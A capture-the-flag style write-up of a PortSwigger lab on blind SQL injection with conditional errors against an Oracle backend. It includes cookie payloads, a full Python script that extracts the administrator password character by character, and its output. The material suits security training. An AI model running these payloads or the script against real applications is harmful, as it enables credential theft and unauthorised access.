# Lab: Blind SQL injection with conditional errors

> This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows. If the SQL query causes an error, then the application returns a custom error message. The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user. To solve the lab, log in as the `administrator` user.

## Solution

1. **Identify the Injection Point**: As mentioned in the lab description, the injection point is the `TrackingId` cookie. Intercept a standard `GET` request in Burp Suite and send it to Burp Repeater to test how the server handles modified cookie values:

<img width="661" height="486" alt="Screenshot 2026-11-28 at 21 34 27" src="https://github.com/user-attachments/assets/0fea670e-06bd-4875-9f3a-0349d22abe3d" />

- **Single Quote Test**: Appending a single quotation mark (`'`) to the `TrackingId` cookie triggers a `500 Internal Server Error`:

```
TrackingId=j2ISGgbLLQZPMQwy';
```

<img width="1331" height="541" alt="Screenshot 2026-11-28 at 21 36 32" src="https://github.com/user-attachments/assets/e4e5cf1e-cf3a-4461-917c-bb55708d59a0" />

- **Escaped Quote Test**: Adding a second single quotation mark (`''`) balances the string syntax and restores the normal `200 OK` response:

```
TrackingId=j2ISGgbLLQZPMQwy'';
```

<img width="1333" height="579" alt="Screenshot 2026-11-28 at 21 37 03" src="https://github.com/user-attachments/assets/65cf2579-fcea-4ed1-837e-5697453d7890" />

This change in behavior indicates that our input is being concatenated directly into a backend SQL query, where an unclosed quote causes a syntax error.

2. **Confirm SQL Execution and Identify the Database Type**: Next, verify that the server is actually executing injected SQL syntax rather than simply rejecting stray quote characters by concatenating a valid subquery:

```
'||(SELECT '')||'
```

This returns a `500 Internal Server Error`, which happens on Oracle databases because every `SELECT` statement must include a `FROM` clause specifying a valid table. Testing with Oracle's built-in `dual` dummy table confirms this:

```
||(SELECT '' FROM dual)||'
```

for which you can see the screenshot bellow whihc gives us 200 OK response andc onfirms it is a oracle databse whicb specificically requires the tabel name to be specified.

<img width="1332" height="485" alt="Screenshot 2026-11-28 at 21 41 42" src="https://github.com/user-attachments/assets/d83d6b8a-d48e-4ee5-bc50-98faceee87f9" />

As shown below, the server responds with `200 OK`, confirming both SQL injection and an **Oracle** backend:

To further confirm that errors are driven by query evaluation, query a non-existent table (`dairy_farm`), which triggers a `500` error:

```
|(SELECT '' FROM dairy_farm)||'
```

<img width="1318" height="535" alt="Screenshot 2026-11-28 at 21 44 31" src="https://github.com/user-attachments/assets/f7a00d94-d3a8-432c-ab04-0767d9e29348" />


3. **Verify the `users` Table and Conditional Error Logic**: Confirm that the `users` table exists by selecting an empty string from it (limiting to one row via `ROWNUM = 1` so the subquery returns a single scalar value):

```
'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
```

The server returns `200 OK`, verifying that the `users` table exists:

<img width="1331" height="562" alt="Screenshot 2026-11-28 at 21 46 06" src="https://github.com/user-attachments/assets/ac14e07a-ca8a-476b-b925-7798c4e6f6f8" />

Now, test conditional error triggering using a `CASE` statement with `TO_CHAR(1/0)` (which forces a divide-by-zero error when evaluated):

- **True Condition (`500 Internal Server Error`)**:
  
```
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

- **False Condition (`200 OK`)**:

```
'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

4. **Automate Password Extraction**: By replacing `1=1` with conditions checking the `administrator` user's password length and character positions (using `SUBSTR(password, <pos>, 1)`), we can automate the extraction process with a Python script:
   
```
#!/usr/bin/env python3
"""
PortSwigger lab helper: Blind SQL injection with conditional errors
(Oracle backend, via the TrackingId cookie).

Oracle doesn't let us distinguish TRUE/FALSE by page content here --
instead, the lab is built so that:
  - condition TRUE  -> CASE triggers TO_CHAR(1/0) -> divide-by-zero ->
                        HTTP 500 (error page)
  - condition FALSE -> CASE returns '' -> no error -> HTTP 200

So our oracle is simply: did we get a 500 or a 200?

Payload shape (from the lab solution):
  xyz'||(SELECT CASE WHEN <condition> THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'

When the condition itself needs to reference the users table, you put
"FROM users WHERE username='administrator'" instead of "FROM dual",
e.g.:
  xyz'||(SELECT CASE WHEN LENGTH(password)>5 THEN TO_CHAR(1/0) ELSE '' END
         FROM users WHERE username='administrator')||'

Usage:
  python3 blind_sqli_conditional_errors.py \
      --host 0aXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX.web-security-academy.net \
      --session-cookie <your session cookie> \
      --tracking-id xyz
"""

import argparse
import requests
import string

TRUE_STATUS = 500   # condition TRUE -> divide-by-zero error
FALSE_STATUS = 200  # condition FALSE -> normal response


def build_cookie(base_tracking_id: str, condition: str) -> str:
    """
    condition: a full boolean SQL condition, e.g. "1=1" or
               "LENGTH(password)>5" (table context supplied separately).
    This wraps it in the Oracle CASE/TO_CHAR(1/0) trick and selects from
    the `users` table filtered to the administrator row.
    """
    return (
        f"{base_tracking_id}'||(SELECT CASE WHEN {condition} "
        f"THEN TO_CHAR(1/0) ELSE '' END FROM users "
        f"WHERE username='administrator')||'"
    )


def make_request(session_obj: requests.Session, host: str, tracking_cookie: str, session_cookie: str) -> requests.Response:
    url = f"https://{host}/"
    cookies = {
        "TrackingId": tracking_cookie,
        "session": session_cookie,
    }
    headers = {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }
    return session_obj.get(url, cookies=cookies, headers=headers, timeout=15)


def is_true(resp: requests.Response) -> bool:
    # TRUE condition -> divide-by-zero -> HTTP 500
    return resp.status_code == TRUE_STATUS


def confirm_admin_exists(sess, host, base_tracking_id, session_cookie, verbose=True):
    condition = "(1=1)"
    cookie = build_cookie(base_tracking_id, condition)
    resp = make_request(sess, host, cookie, session_cookie)
    result = is_true(resp)
    if verbose:
        print(f"[check] administrator exists? -> status {resp.status_code} -> {'TRUE' if result else 'false'}")
    return result


def find_password_length(sess, host, base_tracking_id, session_cookie, max_len=40, verbose=True):
    for length in range(1, max_len + 1):
        condition = f"LENGTH(password)>{length}"
        cookie = build_cookie(base_tracking_id, condition)
        resp = make_request(sess, host, cookie, session_cookie)
        result = is_true(resp)
        if verbose:
            print(f"[length] LENGTH(password)>{length:>2} -> status {resp.status_code} -> {'TRUE' if result else 'false'}")
        if not result:
            # First length where LENGTH(password)>N is FALSE means
            # password length == N (since N-1 was TRUE, or N==0 edge case)
            print(f"\n[+] Password length found: {length}\n")
            return length
    raise RuntimeError("Password length not found within max_len range; increase --max-len")


def find_password(sess, host, base_tracking_id, session_cookie, pwd_length, charset=None, verbose=True):
    if charset is None:
        # Lab explicitly states: lowercase alphanumeric only
        charset = string.ascii_lowercase + string.digits

    found = ""
    for position in range(1, pwd_length + 1):
        found_char = None
        for ch in charset:
            condition = f"SUBSTR(password,{position},1)='{ch}'"
            cookie = build_cookie(base_tracking_id, condition)
            resp = make_request(sess, host, cookie, session_cookie)
            result = is_true(resp)
            if verbose:
                print(f"[char {position:>2}] trying '{ch}' -> status {resp.status_code} -> {'TRUE' if result else 'false'}")
            if result:
                found_char = ch
                found += ch
                print(f"  -> position {position}: '{ch}'  (so far: {found})")
                break
        if found_char is None:
            print(f"[!] Could not determine character at position {position}. "
                  f"Try expanding the charset.")
            found += "?"
    return found


def main():
    parser = argparse.ArgumentParser(description="Blind SQLi (conditional errors, Oracle) solver for PortSwigger lab")
    parser.add_argument("--host", required=True, help="Lab host, e.g. 0a....web-security-academy.net")
    parser.add_argument("--session-cookie", required=True, help="Value of the 'session' cookie from your browser")
    parser.add_argument("--tracking-id", required=True,
                         help="The raw TrackingId value WITHOUT the injected SQL, e.g. xyz")
    parser.add_argument("--max-len", type=int, default=40, help="Max password length to try (default 40)")
    parser.add_argument("--charset", default=None,
                         help="Custom charset to brute force, default = lowercase+digits")
    args = parser.parse_args()

    sess = requests.Session()

    print("[*] Step 0: Confirming administrator user exists...\n")
    if not confirm_admin_exists(sess, args.host, args.tracking_id, args.session_cookie):
        print("[!] Could not confirm administrator exists via error oracle. "
              "Double-check your session cookie and tracking-id, then re-run.")
        return

    print("\n[*] Step 1: Finding password length...\n")
    pwd_length = find_password_length(
        sess, args.host, args.tracking_id, args.session_cookie, max_len=args.max_len
    )

    print("[*] Step 2: Brute-forcing password characters...\n")
    password = find_password(
        sess, args.host, args.tracking_id, args.session_cookie, pwd_length,
        charset=args.charset
    )

    print(f"\n[+] Recovered administrator password: {password}")


if __name__ == "__main__":
    main()
```

Run the script against the target lab instance:

```
python3 blind_sqli_conditional_errors.py --host 0a8500fa031d108780f3083d006b00e1.web-security-academy.net --session-cookie Ip0cQoNdby7ykMGtqq1UBDF5r7bTxzte --tracking-id WlxpbTSB7kHtw7pd
```

The script tests each character position until an HTTP `500` response confirms a match, revealing the full password:

```
.
.
.
[char 20] trying 'n' -> status 200 -> false
[char 20] trying 'o' -> status 200 -> false
[char 20] trying 'p' -> status 200 -> false
[char 20] trying 'q' -> status 200 -> false
[char 20] trying 'r' -> status 200 -> false
[char 20] trying 's' -> status 200 -> false
[char 20] trying 't' -> status 200 -> false
[char 20] trying 'u' -> status 200 -> false
[char 20] trying 'v' -> status 200 -> false
[char 20] trying 'w' -> status 200 -> false
[char 20] trying 'x' -> status 200 -> false
[char 20] trying 'y' -> status 200 -> false
[char 20] trying 'z' -> status 200 -> false
[char 20] trying '0' -> status 200 -> false
[char 20] trying '1' -> status 200 -> false
[char 20] trying '2' -> status 200 -> false
[char 20] trying '3' -> status 200 -> false
[char 20] trying '4' -> status 200 -> false
[char 20] trying '5' -> status 200 -> false
[char 20] trying '6' -> status 200 -> false
[char 20] trying '7' -> status 200 -> false
[char 20] trying '8' -> status 200 -> false
[char 20] trying '9' -> status 500 -> TRUE
  -> position 20: '9'  (so far: yilag9ecebkzqddbmy89)

[+] Recovered administrator password: yilag9ecebkzqddbmy89
```

Finally, log in as `administrator` using the recovered password (`yilag9ecebkzqddbmy89`) to solve the lab.
